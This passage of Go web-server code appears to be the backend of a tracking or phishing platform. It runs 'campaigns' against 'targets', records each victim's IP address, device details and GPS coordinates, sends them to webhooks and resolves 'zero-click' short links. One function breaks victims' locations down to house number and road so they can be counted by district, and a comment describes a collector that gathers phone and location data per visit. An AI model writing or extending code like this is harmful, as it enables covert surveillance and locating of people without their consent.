		recordUUID.String(), utils.NullIfEmpty(campaignID), ipAddr, userAgent, deviceInfo, gpsData,
		utils.NullIfZero(middleware.ClientPort(c)),
	); err != nil {
		log.Error().Err(err).Msg("Failed to store gps record")
	}

	// Fire auto-reply on GPS data collection
	h.triggerAutoReply(campaignID, "gps")

	// Fire webhook on GPS event
	h.triggerWebhook(campaignID, "gps", fiber.Map{
		"campaign_id": campaignID,
		"ip_address":  ipAddr,
		"user_agent":  userAgent,
		"device_info": deviceInfo,
		"gps_data":    gpsData,
		"timestamp":   time.Now().Unix(),
	})

	redirectURL, _ := body["redirect_url"].(string)

	return c.JSON(fiber.Map{
		"success": true,
		"message": "Data finalized",
		"data":    fiber.Map{"redirect": redirectURL},
	})
}

// ScheduleCampaign creates a campaign with scheduled_at time
func (h *CampaignHandler) ScheduleCampaign(c fiber.Ctx) error {
	userID := middleware.GetUserID(c)
	var req struct {
		TargetID    string `json:"target_id"`
		TemplateID  string `json:"template_id"`
		Name        string `json:"name"`
		Link        string `json:"link"`
		ScheduledAt string `json:"scheduled_at"`
	}
	if err := json.Unmarshal(c.Request().Body(), &req); err != nil {
		return c.JSON(fiber.Map{"success": false, "error": "Invalid request"})
	}

	schedTime, err := time.Parse(time.RFC3339, req.ScheduledAt)
	if err != nil {
		schedTime, err = time.Parse("2006-01-02 15:04:05", req.ScheduledAt)
	}
	if err != nil {
		return c.JSON(fiber.Map{"success": false, "error": "Invalid scheduled_at format. Use ISO 8601: 2006-01-02T15:04:05Z"})
	}

	if schedTime.Before(time.Now()) {
		return c.JSON(fiber.Map{"success": false, "error": "Scheduled time must be in the future"})
	}

	campaign, err := h.schedulerService.ScheduleCampaign(req.TargetID, req.TemplateID, req.Name, req.Link, userID, &schedTime)
	if err != nil {
		return c.JSON(fiber.Map{"success": false, "error": err.Error()})
	}

	return c.JSON(fiber.Map{"success": true, "data": campaign, "message": "Campaign scheduled"})
}

// CancelCampaign cancels a scheduled campaign
func (h *CampaignHandler) CancelCampaign(c fiber.Ctx) error {
	campaignID := c.Params("id")

	// Verify campaign exists and is scheduled/draft
	var status string
	err := database.DB.QueryRow("SELECT status FROM campaigns WHERE id = ?", campaignID).Scan(&status)
	if err != nil || status == "" {
		return c.JSON(fiber.Map{"success": false, "error": "Campaign not found"})
	}

	if status != "draft" {
		return c.JSON(fiber.Map{"success": false, "error": "Campaign is already active or expired"})
	}

	err = h.schedulerService.CancelCampaign(campaignID)
	if err != nil {
		return c.JSON(fiber.Map{"success": false, "error": err.Error()})
	}

	return c.JSON(fiber.Map{"success": true, "message": "Campaign cancelled"})
}

// ListScheduledCampaigns returns all scheduled campaigns for the user
func (h *CampaignHandler) ListScheduledCampaigns(c fiber.Ctx) error {
	userID := middleware.GetUserID(c)

	campaigns, err := h.schedulerService.ListScheduledCampaigns(userID)
	if err != nil {
		return c.JSON(fiber.Map{"success": false, "error": err.Error()})
	}

	return c.JSON(fiber.Map{"success": true, "data": campaigns})
}

// boolVal converts a bool to a string "0" or "1" for SQL INSERT
func boolVal(v bool) string {
	if v {
		return "1"
	}
	return "0"
}

// intFromMap reads a numeric JSON value as an int, tolerating float encoding.
func intFromMap(m map[string]interface{}, key string) int {
	if v, ok := m[key].(float64); ok {
		return int(v)
	}
	return 0
}

// floatFromMap reads a numeric JSON value as a float64.
func floatFromMap(m map[string]interface{}, key string) float64 {
	if v, ok := m[key].(float64); ok {
		return v
	}
	return 0
}

// mergeStructuredAddress stores the parsed address parts inside the location JSON.
//
// No migration needed (location is already JSON), and the parts are what make the
// data queryable: "how many victims in เขตบางรัก" is impossible against a single
// flattened string.
func (h *CampaignHandler) mergeStructuredAddress(recordID string, addr services.StructuredAddress) {
	if recordID == "" || addr.IsEmpty() {
		return
	}

	var cur string
	if err := database.DB.QueryRow(
		"SELECT COALESCE(CAST(location AS TEXT), '') FROM data_records WHERE id = ?", recordID,
	).Scan(&cur); err != nil {
		return
	}

	m := fiber.Map{}
	if cur != "" && cur != "{}" {
		_ = json.Unmarshal([]byte(cur), &m)
	}
	if addr.HouseNumber != "" {
		m["addr_house_number"] = addr.HouseNumber
	}
	if addr.Road != "" {
		m["addr_road"] = addr.Road
	}
	if addr.Neighbourhood != "" {
		m["addr_neighbourhood"] = addr.Neighbourhood
	}
	if addr.Subdistrict != "" {
		m["addr_subdistrict"] = addr.Subdistrict
	}
	if addr.District != "" {
		m["addr_district"] = addr.District
	}
	if addr.Province != "" {
		m["addr_province"] = addr.Province
	}
	if addr.Postcode != "" {
		m["addr_postcode"] = addr.Postcode
	}
	if addr.PlaceName != "" {
		m["addr_place_name"] = addr.PlaceName
		m["addr_place_type"] = addr.PlaceType
	}

	out, err := json.Marshal(m)
	if err != nil {
		return
	}
	database.DB.Exec("UPDATE data_records SET location = ? WHERE id = ?", string(out), recordID)
}

// resolveZeroClickCampaignID turns a zero-click short code into its campaign id.
func resolveZeroClickCampaignID(s string) string {
	s = strings.TrimSpace(s)
	if s == "" || database.DB == nil {
		return ""
	}
	if _, err := uuid.Parse(s); err == nil {
		return s
	}
	s = strings.TrimPrefix(s, "/z/")

	var id string
	err := database.DB.QueryRow(
		`SELECT CAST(id AS TEXT) FROM zero_click_campaigns
		  WHERE short_link = ? AND status <> 'deleted' LIMIT 1`, "/z/"+s,
	).Scan(&id)
	if err != nil {
		return ""
	}
	return id
}

// visitLocks serialises find-or-create per client_sid.
//
// The collector sends several payloads for one visit, and they can arrive in the same
// millisecond. Each one looked the sid up, found nothing because none had committed yet, and
// inserted — so one visit became three rows with the phone on one and the location on another.
//
// A keyed mutex closes that window. The process is a single container, so an in-process lock is
// sufficient, and it behaves the same on SQLite and PostgreSQL where a partial unique index
// would need a different migration on each.
var visitLocks sync.Map

// lockVisit returns the mutex for a visit and the function that releases it.
func lockVisit(sid string) func() {
	if sid == "" {
		return func() {}
	}
	actual, _ := visitLocks.LoadOrStore(sid, &sync.Mutex{})
	mu := actual.(*sync.Mutex)
	mu.Lock()
	return mu.Unlock
}
